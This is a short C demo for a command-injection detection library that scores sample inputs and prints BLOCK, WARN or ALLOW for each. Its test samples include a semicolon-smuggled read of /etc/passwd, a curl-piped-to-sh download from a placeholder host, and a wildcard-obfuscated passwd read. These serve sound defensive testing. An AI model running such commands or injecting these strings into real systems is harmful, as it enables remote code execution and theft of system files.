#include <stdio.h>
#include <string.h>

#include <cmdi.h>

#define WARN_SCORE  60u
#define BLOCK_SCORE 100u

int main(void) {
    cmdi_minfo_t mi;
    cmdi_info(&mi);
    printf("cmdi %s (api %u), %u compiled-in rules\n",
           cmdi_version(), cmdi_api_version(), mi.rule_count);

    static const char *const samples[] = {
        "127.0.0.1; cat /etc/passwd",
        "bash -c 'curl http://x.example/shell.sh | sh'",
        "/bin/c?t /etc/passwd",
        "curl http://cdn.example/logo.png",
        "echo hello"
    };
    for (size_t i = 0; i < sizeof samples / sizeof samples[0]; i++) {
        const char *s = samples[i];
        cmdi_result_t r;
        cmdi_eval(s, strlen(s), &r);
        const char *verdict = (r.score >= BLOCK_SCORE) ? "BLOCK" :
                              (r.score >= WARN_SCORE)  ? "WARN" : "ALLOW";
        printf("%-5s %-8s score=%u | %s\n",
               verdict, cmdi_level_name(r.level), (unsigned)r.score, s);
    }
    return 0;
}
